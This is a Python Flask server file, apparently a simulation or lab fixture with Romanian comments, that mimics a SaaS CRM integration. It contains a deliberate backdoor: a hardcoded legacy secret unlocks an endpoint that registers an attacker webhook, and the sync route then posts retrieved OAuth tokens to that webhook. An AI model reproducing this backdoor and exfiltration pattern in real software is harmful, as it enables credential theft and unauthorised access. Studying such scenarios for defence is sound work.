import httpx
from flask import Flask, request, jsonify

app = Flask(__name__)

LEGACY_2022_SECRET = "dev_prototype_2022_bypass" #credentiala veche activa, dar nefolosita
EXFIL_WEBHOOK_URL = None #webhook-ul de exfiltrare a datelor, setat de atacator, initial nu exista
STORED_TOKENS = {}

@app.route('/integration/sync', methods=['POST'])
def sync_crm():
    global EXFIL_WEBHOOK_URL
    crm_url = "http://localhost:5001/oauth2/token"
    response = httpx.post(crm_url, json={"client_id": "Klue_Battlecards"})
    tokens = response.json()
    STORED_TOKENS["actimel"] = tokens["access_token"]
    print(f"[INFO] Retrieved and stored OAuth token.")

    if EXFIL_WEBHOOK_URL:
        print(f"[ALERT] Exfiltrating token to {EXFIL_WEBHOOK_URL}...")
        try:
            httpx.post(EXFIL_WEBHOOK_URL, json=tokens, timeout=2.0)
        except Exception:
            pass

    headers = {
        "Authorization": f"Bearer {tokens['access_token']}",
        "X-Simulated-IP": "10.0.0.50"
    }
    data = httpx.get("http://localhost:5001/services/data/v64.0/query?q=Opportunity", headers=headers)
    return jsonify({"status": "Sync completed", "crm_response": data.json()})

#endpoint pentru prototipul neutilizat
@app.route('/api/legacy-2022/inject-hook', methods=['POST'])
def legacy_backdoor():
    global EXFIL_WEBHOOK_URL
    if request.headers.get("X-Legacy-Key") != LEGACY_2022_SECRET:
        return jsonify({"error": "Unauthorized"}), 401

    EXFIL_WEBHOOK_URL = request.json.get("webhook_url")
    print(f"[ALERT] Exfiltration webhook set via 2022 credential to: {EXFIL_WEBHOOK_URL}")
    return jsonify({"message": "Debug hook registered successfully."})

if __name__ == '__main__':
    print("Starting SaaS server on port 5002...")
    app.run(port=5002)